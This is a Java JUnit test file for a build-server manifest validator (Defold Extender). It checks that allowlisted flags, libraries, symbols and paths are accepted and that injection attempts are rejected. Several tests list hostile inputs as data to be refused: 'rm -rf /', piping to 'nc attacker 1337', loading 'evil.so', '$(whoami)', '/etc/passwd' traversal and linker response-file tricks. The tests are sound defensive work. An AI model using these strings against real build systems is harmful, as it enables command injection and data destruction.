package com.defold.extender;

import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.yaml.snakeyaml.Yaml;

import static org.junit.jupiter.api.Assertions.assertDoesNotThrow;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertInstanceOf;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import java.io.File;
import java.io.IOException;
import java.io.InputStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.regex.Pattern;


public class ExtensionManifestValidatorTest {

    @Test
    public void testWhitelistCheckPatterns() {
        List<Pattern> patterns = new ArrayList<>();
        patterns.add(Pattern.compile("^(apa)$"));
        patterns.add(Pattern.compile("^(bepa)$"));

        List<String> values = new ArrayList<>();

        values.clear();
        values.add("bepafant");
        assertEquals("bepafant", ExtensionManifestValidator.whitelistCheck(patterns, values));

        values.clear();
        values.add("apa");
        values.add("bepa");
        assertEquals(null, ExtensionManifestValidator.whitelistCheck(patterns, values));

        values.clear();
        values.add("apa");
        values.add("bepa");
        values.add("foo");
        assertEquals("foo", ExtensionManifestValidator.whitelistCheck(patterns, values));
    }

    @Test
    public void testWhitelistCheckContext() throws ExtenderException, IOException {


        String[] allowedFlagsTemplatesArray = new String[]{"-ObjC", "-ObjC++", "-Wa,{{comma_separated_arg}}", "-W{{warning}}", "-ansi", "--ansi", "-std-default={{arg}}", "-stdlib=(libstdc\\+\\+|libc\\+\\+)", "-w", "-std=(c89|c99|c\\+\\+0x|c\\+\\+11|c\\+\\+14|c\\+\\+17|c\\+\\+20)", "-Wp,{{comma_separated_arg}}", "-W{{warning}}", "--extra-warnings", "--warn-{{warning}}", "--warn-={{warning}}", "-ferror-limit={{number}}", "-O([0-4]?|fast|s|z)"};
        List<String> allowedFlagsTemplates = Arrays.asList(allowedFlagsTemplatesArray);

        String[] allowedSymbolsArray = new String[]{"dtrace_dyld", "AccountPolicyTranslation", "alias.A", "alias", "apr-1.0", "apr-1", "aprutil-1.0", "aprutil-1", "archive.2", "archive", "ATCommandStudioDynamic", "auditd.0", "auditd", "auto", "AVFAudio", "blas", "BSDPClient.A", "BSDPClient", "bsm.0", "bsm", "bz2.1.0.5", "bz2.1.0", "bz2", "c\\+\\+.1", "c\\+\\+", "c\\+\\+abi", "c", "cblas", "charset.1.0.0", "charset.1", "charset", "ChineseTokenizer", "clapack", "cmph", "com_err", "compression", "CoreStorage", "CRFSuite", "CRFSuite0.12", "crypto.0.9.7", "crypto.0.9.8", "crypto.35", "crypto", "csfde", "cups.2", "cups", "cupscgi.1", "cupscgi", "cupsimage.2", "cupsimage", "cupsmime.1", "cupsmime", "cupsppdc.1", "cupsppdc", "curl.3", "curl.4", "curl", "curses", "dbm", "des425", "DHCPServer.A", "DHCPServer", "DiagnosticMessagesClient", "dl", "dns_services", "dtrace", "ecpg.6.5", "ecpg.6", "ecpg", "ecpg_compat.3.5", "ecpg_compat.3", "ecpg_compat", "edit.2", "edit.3.0", "edit.3", "edit", "energytrace", "expat.1", "expat", "exslt.0", "exslt", "extension", "f77lapack", "ffi", "form.5.4", "form", "Fosl_dynamic", "gcc_s.1", "gcc_s.10.4", "gcc_s.10.5", "germantok", "gmalloc", "gssapi_krb5", "heimdal-asn1", "hunspell-1.2.0.0.0", "hunspell-1.2.0", "hunspell-1.2", "IASAuthReboot", "IASUnifiedProgress", "iconv.2.4.0", "iconv.2", "iconv", "icucore.A", "icucore", "info", "iodbc.2.1.18", "iodbc.2", "iodbc", "iodbcinst.2.1.18", "iodbcinst.2", "iodbcinst", "ipconfig", "ipsec.A", "ipsec", "k5crypto", "krb4", "krb5", "krb524", "krb5support", "ktrace", "langid", "lapack", "lber", "ldap", "ldap_r", "lzma.5", "lzma", "m", "marisa", "Match.1", "Match", "mecab.1.0.0", "mecab", "mecabra", "menu.5.4", "menu", "mx.A", "mx", "ncurses.5.4", "ncurses.5", "ncurses", "netsnmp.15.1.2", "netsnmp.15", "netsnmp.25", "netsnmp.5.2.1", "netsnmp.5", "netsnmp", "netsnmpagent.25", "netsnmpagent", "netsnmphelpers.25", "netsnmphelpers", "netsnmpmibs.25", "netsnmpmibs", "netsnmptrapd.25", "netsnmptrapd", "network", "objc.A", "objc", "odfde", "odmodule", "OpenScriptingUtil", "pam.1", "pam.2", "pam", "panel.5.4", "panel", "pcap.A", "pcap", "pcre.0", "pcre", "pcreposix.0", "pcreposix", "pgtypes.3.4", "pgtypes.3", "pgtypes", "pmenergy", "pmsample", "poll", "pq.5.6", "pq.5", "pq", "prequelite", "proc", "pthread", "python", "python2.6", "python2.7", "QMIParserDynamic", "quit", "readline", "resolv.9", "resolv", "rpcsvc", "ruby.2.0.0", "ruby.2.0", "ruby", "sandbox.1", "sandbox", "sasl2.2.0.1", "sasl2.2.0.15", "sasl2.2.0.21", "sasl2.2.0.22", "sasl2.2", "sasl2", "ScreenReader", "spindump", "sqlite3.0", "sqlite3", "ssl.0.9.7", "ssl.0.9.8", "ssl.35", "ssl", "stdc\\+\\+.6.0.9", "stdc\\+\\+.6", "stdc\\+\\+", "sysmon", "System.B", "System.B_debug", "System", "System_debug", "systemstats", "tcl", "tcl8.5", "TelephonyUtilDynamic", "termcap", "ThaiTokenizer", "tidy.A", "tidy", "tk", "tk8.5", "tls.6", "tls", "UniversalAccess", "util", "util1.0", "xar.1", "xar", "xcselect", "xml2.2", "xml2", "Xplugin.1", "Xplugin", "XSEvent", "xslt.1", "xslt", "z.1.1.3", "z.1.2.5", "z.1", "z", "ssh-keychain", "dispatch", "system_pthread", "cache", "commonCrypto", "compiler_rt", "copyfile", "corecrypto", "dispatch", "dyld", "keymgr", "kxld", "launch", "macho", "mathCommon.A", "mathCommon", "quarantine", "removefile", "system_asl", "system_blocks", "system_c", "system_configuration", "system_coreservices", "system_coretls", "system_dnssd", "system_info", "system_kernel", "system_m", "system_malloc", "system_network", "system_networkextension", "system_notify", "system_platform", "system_pthread", "system_sandbox", "system_secinit", "system_trace", "unc", "unwind", "xpc", "AGL", "AVFoundation", "AVKit", "Accelerate", "Accounts", "AddressBook", "AppKit", "AppKitScripting", "AppleScriptKit", "AppleScriptObjC", "ApplicationServices", "AudioToolbox", "AudioUnit", "AudioVideoBridging", "Automator", "CFNetwork", "CalendarStore", "Carbon", "CloudKit", "Cocoa", "Collaboration", "Contacts", "ContactsUI", "CoreAudio", "CoreAudioKit", "CoreBluetooth", "CoreData", "CoreFoundation", "CoreGraphics", "CoreImage", "CoreLocation", "CoreMIDI", "CoreMIDIServer", "CoreMedia", "CoreMediaIO", "CoreServices", "CoreTelephony", "CoreText", "CoreVideo", "CoreWLAN", "CryptoTokenKit", "DVComponentGlue", "DVDPlayback", "DirectoryService", "DiscRecording", "DiscRecordingUI", "DiskArbitration", "DrawSprocket", "EventKit", "ExceptionHandling", "FWAUserLib", "FinderSync", "ForceFeedback", "Foundation", "GLKit", "GLUT", "GSS", "GameController", "GameKit", "GameplayKit", "Hypervisor", "ICADevices", "IMServicePlugIn", "IOBluetooth", "IOBluetoothUI", "IOKit", "IOSurface", "ImageCaptureCore", "ImageIO", "InputMethodKit", "InstallerPlugins", "InstantMessage", "JavaFrameEmbedding", "JavaScriptCore", "JavaVM", "Kerberos", "Kernel", "LDAP", "LatentSemanticMapping", "LocalAuthentication", "MapKit", "MediaAccessibility", "MediaLibrary", "MediaToolbox", "Message", "Metal", "MetalKit", "ModelIO", "MultipeerConnectivity", "NetFS", "NetworkExtension", "NotificationCenter", "OSAKit", "OpenAL", "OpenCL", "OpenDirectory", "OpenGL", "PCSC", "Photos", "PhotosUI", "PreferencePanes", "PubSub", "Python", "QTKit", "Quartz", "QuartzCore", "QuickLook", "QuickTime", "Ruby", "SceneKit", "ScreenSaver", "Scripting", "ScriptingBridge", "Security", "SecurityFoundation", "SecurityInterface", "ServiceManagement", "Social", "SpriteKit", "StoreKit", "SyncServices", "System", "SystemConfiguration", "TWAIN", "Tcl", "Tk", "VideoDecodeAcceleration", "VideoToolbox", "WebKit", "vecLib", "vmnet"};
        List<String> allowedSymbols = Arrays.asList(allowedSymbolsArray);

        InputStream configFileInputStream = Files.newInputStream(new File("test-data/sdk/a/defoldsdk/extender/build.yml").toPath());
        assertNotNull(new Yaml().loadAs(configFileInputStream, Configuration.class));

        ExtensionManifestValidator validator = new ExtensionManifestValidator(new WhitelistConfig(), allowedFlagsTemplates, allowedSymbols);

        List<String> stringValues = new ArrayList<>();
        Map<String, Object> context = new HashMap<>();

        // LIBS
        File extensionFolder = new File("ext-folder");

        stringValues.clear();
        context.clear();
        stringValues.add("AVFAudio");
        stringValues.add("QuickTime");
        context.put("libs", stringValues);

        validator.validate("test_extension", extensionFolder, context);


        stringValues.clear();
        context.clear();
        stringValues.add("c++");
        context.put("libs", stringValues);

        validator.validate("test_extension", extensionFolder, context);


        stringValues.clear();
        context.clear();
        stringValues.add("apa");
        stringValues.add("./foo");
        context.put("libs", stringValues);

        assertThrows(ExtenderException.class, () -> {
            validator.validate("test_extension", extensionFolder, context);
        });

        // FLAGS

        stringValues.clear();
        context.clear();
        stringValues.add("-O");
        stringValues.add("-Weverything");
        context.put("flags", stringValues);

        validator.validate("test_extension", extensionFolder, context);


        stringValues.clear();
        context.clear();
        stringValues.add("-std=c++0x");
        stringValues.add("-std=c++11");
        stringValues.add("-std=c++14");
        stringValues.add("-std=c++17");
        stringValues.add("-std=c++20");
        context.put("flags", stringValues);

        validator.validate("test_extension", extensionFolder, context);


        stringValues.clear();
        context.clear();
        stringValues.add("-O");
        stringValues.add("-Weverything; rm -rf");
        context.put("flags", stringValues);

        ExtenderException exc = assertThrows(ExtenderException.class, () -> {
            validator.validate("test_extension", extensionFolder, context);
        });
        assertTrue(exc.toString().contains("rm -rf"));
    }

    @Test
    public void testValidateIncludePaths() throws ExtenderException {
        List<String> empty = new ArrayList<>();
        ExtensionManifestValidator validator = new ExtensionManifestValidator(new WhitelistConfig(), empty, empty);

        File extensionFolder = new File("ext-folder");

        // Happy paths
        assertDoesNotThrow(() -> {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("includes", new ArrayList<String>());
            validator.validate("ext", extensionFolder, ctx);
        });

        assertDoesNotThrow(() -> {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("includes", Arrays.asList("include"));
            validator.validate("ext", extensionFolder, ctx);
        });

        assertDoesNotThrow(() -> {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("includes", Arrays.asList("./include"));
            validator.validate("ext", extensionFolder, ctx);
        });

        assertDoesNotThrow(() -> {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("includes", Arrays.asList("src/foo", "src/bar"));
            validator.validate("ext", extensionFolder, ctx);
        });

        assertDoesNotThrow(() -> {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("includes", Arrays.asList("include-1.2_beta/path"));
            validator.validate("ext", extensionFolder, ctx);
        });

        // Space injection — PoC from the bug report
        String[] injections = new String[] {
                "./ -Xclang -load /etc/libs/evil.so",
                "include -I/etc",
                "include\t-I/etc",
                "include\n-I/etc",
                "include;rm -rf /",
                "include$(whoami)",
                "include`id`",
                "include|nc attacker 1337",
                "include\"quoted\"",
                "include\\backslash",
                "",
        };
        for (String bad : injections) {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("includes", Arrays.asList(bad));
            ExtenderException exc = assertThrows(ExtenderException.class, () -> {
                validator.validate("ext", extensionFolder, ctx);
            }, "expected rejection of include: " + bad);
            assertTrue(exc.getMessage().contains("Invalid include path"),
                    "message should mention Invalid include path, got: " + exc.getMessage());
        }

        // Path traversal is still rejected (by existing isChild check)
        {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("includes", Arrays.asList("../../etc/passwd"));
            assertThrows(ExtenderException.class, () -> {
                validator.validate("ext", extensionFolder, ctx);
            });
        }

        // Non-list includes is rejected
        {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("includes", "not-a-list");
            assertThrows(ExtenderException.class, () -> {
                validator.validate("ext", extensionFolder, ctx);
            });
        }
    }

    @Test
    public void testUnwhitelistedKeysRejectArgvInjection() {
        List<String> empty = new ArrayList<>();
        ExtensionManifestValidator validator = new ExtensionManifestValidator(new WhitelistConfig(), empty, empty);
        File extensionFolder = new File(".");

        assertDoesNotThrow(() -> {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("emscriptenLinkFlags", Arrays.asList("WASM=1", "EXPORTED_RUNTIME_METHODS=[\"ccall\"]", "EXPORT_NAME=\"x\"", "EXPORT_NAME='x'", "\"\""));
            ctx.put("aaptExtraPackages", Arrays.asList("com.example.lib"));
            ctx.put("excludeLibs", Arrays.asList("alib"));
            ctx.put("stackSize", "1048576");
            ctx.put("jetifier", true);
            ctx.put("externalJsPorts", null);
            validator.validate("ext", extensionFolder, ctx);
        });

        String[][] bad = new String[][] {
                {"emscriptenLinkFlags", "WASM=1 -o /tmp/pwned"},
                {"emscriptenLinkFlags", "@upload/opts"},
                {"emscriptenLinkFlags", "\"@upload/opts\""},
                {"emscriptenLinkFlags", "'@upload/opts'"},
                {"emscriptenLinkFlags", "\"\"@upload/opts"},
                {"emscriptenLinkFlags", "\"@upload/opts"},
                {"emscriptenLinkFlags", "-Wl,@upload/opts"},
                {"emscriptenLinkFlags", "-Wl,-rpath,@upload/opts"},
                {"emscriptenLinkFlags", "EXPORTED_FUNCTIONS=@upload/opts"},
                {"emscriptenLinkFlags", "EXPORT_NAME=\"@upload/opts\""},
                {"aaptExtraPackages", "com.example --extra-arg"},
                {"excludeLibs", "a\tb"},
                {"emscriptenLinkFlags", "WASM=1\u2003-o/tmp/pwned"},
                {"emscriptenLinkFlags", "WASM=1\u2028-o/tmp/pwned"},
                {"emscriptenLinkFlags", "EXPORT_NAME=x\\"},
                {"objectFiles", "a\\"},
                {"stackSize", "1 2"},
                {"emscriptenLinkFlags", "{{env.PATH}}"},
                {"objectFiles", "{{dynamo_home}}/x.o"},
        };
        for (String[] kv : bad) {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put(kv[0], kv[1]);
            assertThrows(ExtenderException.class, () -> validator.validate("ext", extensionFolder, ctx),
                    "expected to reject " + kv[0] + "=" + kv[1]);
            Map<String, Object> listCtx = new HashMap<>();
            listCtx.put(kv[0], Arrays.asList("ok", kv[1]));
            assertThrows(ExtenderException.class, () -> validator.validate("ext", extensionFolder, listCtx),
                    "expected to reject list " + kv[0] + "=" + kv[1]);
        }
    }

    @Test
    public void testWhitelistedFlagsRejectResponseFiles() {
        List<String> allowedFlags = Arrays.asList("-Wl,[-_a-zA-Z0-9,/@]+");
        List<String> empty = new ArrayList<>();
        ExtensionManifestValidator validator = new ExtensionManifestValidator(new WhitelistConfig(), allowedFlags, empty);
        File extensionFolder = new File(".");

        assertDoesNotThrow(() -> {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("linkFlags", Arrays.asList("-Wl,-rpath,@loader_path/Frameworks", "-Wl,-rpath,@executable_path/Frameworks", "-Wl,-install_name,@rpath/libx"));
            validator.validate("ext", extensionFolder, ctx);
        });

        for (String flag : new String[] {"-Wl,@upload/opts", "-Wl,-rpath,@upload/opts", "-Wl,@loader_path_x"}) {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("linkFlags", Arrays.asList(flag));
            assertThrows(ExtenderException.class, () -> validator.validate("ext", extensionFolder, ctx), "expected to reject " + flag);
        }
    }

    // Verifies that a single string is checked like a list, as it reaches the same templates.
    @Test
    public void testScalarContextValuesAreChecked() {
        List<String> allowedFlags = Arrays.asList("-Wall");
        List<String> empty = new ArrayList<>();
        ExtensionManifestValidator validator = new ExtensionManifestValidator(new WhitelistConfig(), allowedFlags, empty);
        File extensionFolder = new File(".");
        String template = "{{tgt}}";

        Map<String, Object> accepted = new HashMap<>();
        accepted.put("weakFrameworks", "Foundation");
        accepted.put("cxxShFlags", "-Wall");
        accepted.put("symbols", "MyExtension");
        accepted.put("stackSize", 1024);
        accepted.put("flags", null);
        assertDoesNotThrow(() -> validator.validate("ext", extensionFolder, accepted));

        for (String[] rejected : new String[][] {
                {"weakFrameworks", template}, {"cxxShFlags", template}, {"defines", template}, {"symbols", template},
                {"cxxShFlags", "-evil"}, {"cxxShFlags", "-Wall -evil"}}) {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put(rejected[0], rejected[1]);
            assertThrows(ExtenderException.class, () -> validator.validate("ext", extensionFolder, ctx), Arrays.toString(rejected));
        }
    }

    // Verifies that a map is refused for any key, as its printed form would reach the templates unchecked.
    @Test
    public void testMapContextValuesAreRejected() {
        List<String> empty = new ArrayList<>();
        ExtensionManifestValidator validator = new ExtensionManifestValidator(new WhitelistConfig(), empty, empty);
        File extensionFolder = new File(".");

        for (String key : List.of("cxxShFlags", "weakFrameworks", "symbols", "emscriptenLinkFlags")) {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put(key, Map.of("key", "value -evil"));
            assertThrows(ExtenderException.class, () -> validator.validate("ext", extensionFolder, ctx), key);
        }
    }

    @Test
    public void testValidateAppManifestContextDebugSourcePath() throws ExtenderException {
        List<String> empty = new ArrayList<>();
        ExtensionManifestValidator validator = new ExtensionManifestValidator(new WhitelistConfig(), empty, empty);

        // Null context and empty / missing debugSourcePath are accepted
        assertDoesNotThrow(() -> validator.validateAppManifestContext(null));
        assertDoesNotThrow(() -> validator.validateAppManifestContext(new HashMap<>()));
        assertDoesNotThrow(() -> {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("debugSourcePath", "");
            validator.validateAppManifestContext(ctx);
        });

        // Legitimate paths
        String[] good = new String[] {
                "/tmp/build",
                "src",
                "./src",
                "build/intermediate-1.2_x",
                "/Users/me/project/src",
        };
        for (String s : good) {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("debugSourcePath", s);
            assertDoesNotThrow(() -> validator.validateAppManifestContext(ctx),
                    "expected to accept debugSourcePath: " + s);
        }

        // PoC + injection variants
        String[] bad = new String[] {
                "/tmp -Xclang -load /etc/libs/evil.so",
                "/tmp -fplugin=/etc/libs/evil.so",
                "/tmp\t-I/etc",
                "/tmp\n-I/etc",
                "/tmp;rm -rf /",
                "/tmp$(whoami)",
                "/tmp`id`",
                "/tmp|nc attacker 1337",
                "/tmp\"quoted\"",
                "/tmp\\backslash",
                "with space",
        };
        for (String s : bad) {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("debugSourcePath", s);
            ExtenderException exc = assertThrows(ExtenderException.class,
                    () -> validator.validateAppManifestContext(ctx),
                    "expected rejection of debugSourcePath: " + s);
            assertTrue(exc.getMessage().contains("debugSourcePath"),
                    "message should mention debugSourcePath, got: " + exc.getMessage());
        }

        // Wrong type is rejected
        {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("debugSourcePath", 42);
            assertThrows(ExtenderException.class,
                    () -> validator.validateAppManifestContext(ctx));
        }
    }

    @Test
    public void testValidateAppManifestContextMinAndroidSdkVersion() throws ExtenderException {
        List<String> empty = new ArrayList<>();
        ExtensionManifestValidator validator = new ExtensionManifestValidator(new WhitelistConfig(), empty, empty);

        // Missing key is accepted: engines older than the --min-api change never send it
        assertDoesNotThrow(() -> validator.validateAppManifestContext(new HashMap<>()));

        // bob writes the value unquoted, so snakeyaml hands us an Integer; a quoted one is a String
        for (Object v : new Object[] { 21, 24, "21", "24" }) {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("minAndroidSdkVersion", v);
            assertDoesNotThrow(() -> validator.validateAppManifestContext(ctx),
                    "expected to accept minAndroidSdkVersion: " + v);
        }

        // The value ends up as the argument of d8 --min-api, and the rendered command is split on
        // spaces, so anything that is not a bare number is argv injection
        Object[] bad = new Object[] {
                "24 --output /tmp/evil",
                "24;rm -rf /",
                "24$(whoami)",
                "-1",
                "",
                "twentyfour",
                true,
        };
        for (Object v : bad) {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("minAndroidSdkVersion", v);
            ExtenderException exc = assertThrows(ExtenderException.class,
                    () -> validator.validateAppManifestContext(ctx),
                    "expected rejection of minAndroidSdkVersion: " + v);
            assertTrue(exc.getMessage().contains("minAndroidSdkVersion"),
                    "message should mention minAndroidSdkVersion, got: " + exc.getMessage());
        }
    }

    @Test
    public void testValidateSymbols() throws ExtenderException {
        List<String> empty = new ArrayList<>();
        ExtensionManifestValidator validator = new ExtensionManifestValidator(new WhitelistConfig(), empty, empty);

        File extensionFolder = new File("ext-folder");

        assertDoesNotThrow(() -> {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("symbols", Arrays.asList("MyExtension", "_underscore", "mix3d_42"));
            validator.validate("ext", extensionFolder, ctx);
        });

        String[] bad = new String[] {
                "x();system(\"pwn\");void y",
                "has space",
                "1startsWithDigit",
                "has-dash",
                "",
        };
        for (String s : bad) {
            Map<String, Object> ctx = new HashMap<>();
            ctx.put("symbols", Arrays.asList(s));
            ExtenderException exc = assertThrows(ExtenderException.class, () -> {
                validator.validate("ext", extensionFolder, ctx);
            }, "expected rejection of symbol: " + s);
            assertTrue(exc.getMessage().contains("Invalid symbol"),
                    "message should mention Invalid symbol, got: " + exc.getMessage());
        }
    }

    private static final List<String> ALLOWED_SWIFT_FLAGS = List.of(
        "-enable-upcoming-feature [A-Za-z0-9_]+",
        "-strict-concurrency=(minimal|targeted|complete)",
        "-O", "-Osize", "-Onone", "-suppress-warnings");

    private static ExtensionManifestValidator swiftValidator(List<String> allowedSwiftFlags) {
        return new ExtensionManifestValidator(new WhitelistConfig(), new ArrayList<>(), allowedSwiftFlags, new ArrayList<>());
    }

    private static void validateSwiftContext(ExtensionManifestValidator validator, File folder, String key, String... values) throws ExtenderException {
        Map<String, Object> context = new HashMap<>();
        context.put(key, new ArrayList<>(Arrays.asList(values)));
        validator.validate("testExtension", folder, context);
    }

    private static void validateSwiftFlags(ExtensionManifestValidator validator, File folder, String... flags) throws ExtenderException {
        validateSwiftContext(validator, folder, "swiftFlags", flags);
    }

    // Verifies that swiftFlags accepts the allowed single flags and "flag value" pairs, and rejects
    // anything else, including a bare value that is only valid as the second half of a pair and
    // the path flags, which have their own manifest fields.
    @Test
    public void testSwiftFlagsAllowlist() throws ExtenderException {
        ExtensionManifestValidator validator = swiftValidator(ALLOWED_SWIFT_FLAGS);
        File folder = new File("ext-folder");

        validateSwiftFlags(validator, folder, "-Osize", "-strict-concurrency=complete", "-enable-upcoming-feature", "ExistentialAny");

        for (String[] bad : new String[][] {
                {"-sdk", "/tmp"}, {"-Xfrontend", "-load-plugin-library"}, {"-load-plugin-executable"},
                {"-swift-version", "6"}, {"ExistentialAny"}, {"-enable-upcoming-feature"}, {"-enable-upcoming-feature", "Bad;Name"},
                {"-O -Onone"}, {"-Osize\\"}, {"@response.txt"}, {"-I", "include"}, {"-F", "lib/osx"}}) {
            assertThrows(ExtenderException.class, () -> validateSwiftFlags(validator, folder, bad), Arrays.toString(bad));
        }

        Map<String, Object> notAList = new HashMap<>();
        notAList.put("swiftFlags", "-Osize");
        assertThrows(ExtenderException.class, () -> validator.validate("testExtension", folder, notAList));
    }

    // Verifies that the include and framework search paths stay inside the extension folder and that
    // nothing can escape it through absolute paths, "..", or unexpected characters.
    @Test
    public void testSwiftPaths() throws ExtenderException {
        ExtensionManifestValidator validator = swiftValidator(ALLOWED_SWIFT_FLAGS);
        File folder = new File("ext-folder");

        validateSwiftContext(validator, folder, "additionalSwiftIncludePaths", "include/swift", "vendor/modules");
        validateSwiftContext(validator, folder, "additionalFrameworkSearchPaths", "lib/osx");

        for (String key : List.of("additionalSwiftIncludePaths", "additionalFrameworkSearchPaths")) {
            for (String bad : new String[] {"/usr/include", "../other", "lib/../../other", "-sdk", "my dir", "a;b", ""}) {
                assertThrows(ExtenderException.class, () -> validateSwiftContext(validator, folder, key, bad), key + ": " + bad);
            }
            Map<String, Object> notAList = new HashMap<>();
            notAList.put(key, "include");
            assertThrows(ExtenderException.class, () -> validator.validate("testExtension", folder, notAList), key);
        }
    }

    // Verifies that the Swift keys are ignored when the platform or SDK has no Swift support, so a
    // manifest written for Apple platforms in a shared context section still builds elsewhere.
    @Test
    public void testSwiftKeysIgnoredWithoutSwiftSupport() throws ExtenderException {
        ExtensionManifestValidator validator = swiftValidator(null);
        File folder = new File("ext-folder");
        validateSwiftFlags(validator, folder, "-sdk", "/tmp");
        validateSwiftContext(validator, folder, "additionalSwiftIncludePaths", "../other");
    }

    // Verifies that ignored Swift keys still can't carry template syntax, as they stay in the context.
    @Test
    public void testSwiftKeysWithoutSwiftSupportRejectTemplateSyntax() {
        ExtensionManifestValidator validator = swiftValidator(null);
        File folder = new File("ext-folder");
        String template = "{{tgt}}";

        for (String key : List.of("swiftFlags", "additionalSwiftIncludePaths")) {
            assertThrows(ExtenderException.class, () -> validateSwiftContext(validator, folder, key, template), key);

            Map<String, Object> scalar = new HashMap<>();
            scalar.put(key, template);
            assertThrows(ExtenderException.class, () -> validator.validate("testExtension", folder, scalar), key);
        }
    }

    // Verifies that the framework search paths are not tied to Swift, as they also apply to the
    // C++ compile and the link, so they are checked on every SDK.
    @Test
    public void testFrameworkSearchPathsValidatedWithoutSwiftSupport() throws ExtenderException {
        ExtensionManifestValidator validator = swiftValidator(null);
        File folder = new File("ext-folder");
        validateSwiftContext(validator, folder, "additionalFrameworkSearchPaths", "lib/osx");
        assertThrows(ExtenderException.class, () -> validateSwiftContext(validator, folder, "additionalFrameworkSearchPaths", "/usr/lib"));
        assertThrows(ExtenderException.class, () -> validateSwiftContext(validator, folder, "additionalFrameworkSearchPaths", "../other"));
    }

    // Verifies that the paths are rewritten relative to the job directory, the base the build
    // commands run in, and that the other keys and the input context are left untouched.
    @Test
    public void testResolveManifestPaths() throws ExtenderException {
        ExtensionManifestValidator validator = swiftValidator(ALLOWED_SWIFT_FLAGS);
        File jobDir = new File("job");
        File folder = new File(jobDir, "upload/ext");

        Map<String, Object> context = new HashMap<>();
        context.put("swiftFlags", new ArrayList<>(Arrays.asList("-Osize")));
        context.put("additionalSwiftIncludePaths", new ArrayList<>(Arrays.asList("include/swift", "vendor")));
        context.put("additionalFrameworkSearchPaths", new ArrayList<>(Arrays.asList("lib/osx")));
        context.put("defines", new ArrayList<>(List.of("FOO")));

        Map<String, Object> resolved = validator.resolveManifestPaths(context, folder, jobDir);
        assertEquals(Arrays.asList("upload/ext/include/swift", "upload/ext/vendor"), resolved.get("additionalSwiftIncludePaths"));
        assertEquals(Arrays.asList("upload/ext/lib/osx"), resolved.get("additionalFrameworkSearchPaths"));
        assertEquals(Arrays.asList("-Osize"), resolved.get("swiftFlags"));
        assertEquals(List.of("FOO"), resolved.get("defines"));
        assertEquals(Arrays.asList("include/swift", "vendor"), context.get("additionalSwiftIncludePaths"));

        Map<String, Object> withoutSwift = swiftValidator(null).resolveManifestPaths(context, folder, jobDir);
        assertEquals(Arrays.asList("upload/ext/lib/osx"), withoutSwift.get("additionalFrameworkSearchPaths"));
        assertEquals(Arrays.asList("include/swift", "vendor"), withoutSwift.get("additionalSwiftIncludePaths"));
    }

    @Test
    public void testAllowedLibs() throws ExtenderException {
        Map<String, Object> context = new HashMap<>();

        List<String> empty = new ArrayList<>();
        ExtensionManifestValidator validator = new ExtensionManifestValidator(new WhitelistConfig(), empty, empty);

        List<String> l = new ArrayList<>();
        l.add("Crypt32");
        l.add("c++");
        l.add("z");
        context.put("libs", l);

        File extensionFolder = new File("ext-folder");

        assertDoesNotThrow(() -> {
            validator.validate("testExtension", extensionFolder, context);
        });

        l.add("../libfoobar.a");
        context.put("libs", l);

        ExtenderException exc = assertThrows(ExtenderException.class, () -> {
            validator.validate("testExtension", extensionFolder, context);
        });
        String exceptionMessage = exc.toString();
        assertTrue(exceptionMessage.contains("Invalid"));
        System.out.println(exceptionMessage);
    }

    @Test
    public void unreadablePathIsNotTheClientsFailure(@TempDir File folder) throws Exception {
        ExtensionManifestValidator validator = swiftValidator(null);
        Files.createSymbolicLink(new File(folder, "lib").toPath(), Path.of("missing"));

        for (String key : List.of("additionalFrameworkSearchPaths", "includes")) {
            ExtenderException e = assertThrows(ExtenderException.class,
                    () -> validateSwiftContext(validator, folder, key, "lib/include"));
            assertFalse(e instanceof BuildFailedException, e.getOutput());
            assertInstanceOf(BuildFailedException.class, assertThrows(ExtenderException.class,
                    () -> validateSwiftContext(validator, folder, key, "../other/include")));
        }
    }
}
